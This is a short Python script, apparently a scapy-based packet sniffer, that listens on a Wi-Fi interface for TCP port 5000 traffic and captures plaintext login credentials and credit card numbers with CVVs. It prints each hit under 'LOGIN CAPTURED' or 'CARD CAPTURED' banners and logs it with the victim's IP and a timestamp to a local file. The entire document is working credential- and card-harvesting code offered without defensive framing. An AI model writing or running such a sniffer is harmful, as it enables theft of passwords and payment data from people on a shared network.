from scapy.all import sniff, Raw
import datetime

LOG_FILE = "captured_data.txt"

def save_to_file(data):
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(data + "\n")

def catch_packet(packet):

    if packet.haslayer(Raw):
        data = packet[Raw].load.decode(errors="ignore")

        ip = packet[0][1].src

        # LOGIN
        if "username=" in data and "password=" in data:
            print("\n========== LOGIN CAPTURED ==========")
            print(f"IP: {ip}")
            print(data)
            print("====================================\n")

            save_to_file(
                f"[{datetime.datetime.now()}] LOGIN | IP:{ip} | {data}"
            )

        # CREDIT CARD
        if "credit_n=" in data and "cvv=" in data:
            print("\n========== CARD CAPTURED ==========")
            print(f"IP: {ip}")
            print(data)
            print("===================================\n")

            save_to_file(
                f"[{datetime.datetime.now()}] CARD | IP:{ip} | {data}"
            )

print("📡 Sniffer Started on WiFi...\n")

sniff(
    iface="Wi-Fi",
    filter="tcp port 5000",
    prn=catch_packet,
    store=False
)